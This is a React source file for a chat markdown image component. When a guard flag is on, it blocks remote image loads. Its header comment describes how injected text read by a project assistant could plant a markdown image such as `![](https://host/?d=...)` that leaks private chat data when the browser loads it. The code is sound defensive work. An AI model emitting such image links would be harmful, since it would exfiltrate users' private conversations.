"use client";

/**
 * Remote content guard for chat markdown. In a project assistant chat the model
 * reads other members' text next to the caller's private chats: an injected
 * `![](https://host/?d=...)` would send data out as soon as the browser loads
 * it. `ChatWorkspace` turns the guard on; the markdown renderers obey it.
 */

import { createContext, useContext, type ComponentPropsWithoutRef } from "react";

export const BlockRemoteContent = createContext(false);

/** True only for URLs that never leave this origin. */
function isLocalSource(src: string): boolean {
  if (src.startsWith("data:") || src.startsWith("blob:")) return true;
  if (typeof window === "undefined") return false;
  try {
    // URL resolution also catches protocol-relative and backslash forms.
    return new URL(src, window.location.href).origin === window.location.origin;
  } catch {
    return false;
  }
}

export function MarkdownImage({
  node: _node,
  src,
  alt,
  ...props
}: ComponentPropsWithoutRef<"img"> & { node?: unknown }) {
  const blocked = useContext(BlockRemoteContent);
  if (typeof src !== "string" || !src) return null;
  if (blocked && !isLocalSource(src)) {
    // Inert text: the address is visible, nothing is requested.
    return (
      <span className="break-all text-muted-foreground">
        [{alt || "img"}: {src}]
      </span>
    );
  }
  // eslint-disable-next-line @next/next/no-img-element
  return <img src={src} alt={alt ?? ""} {...props} />;
}
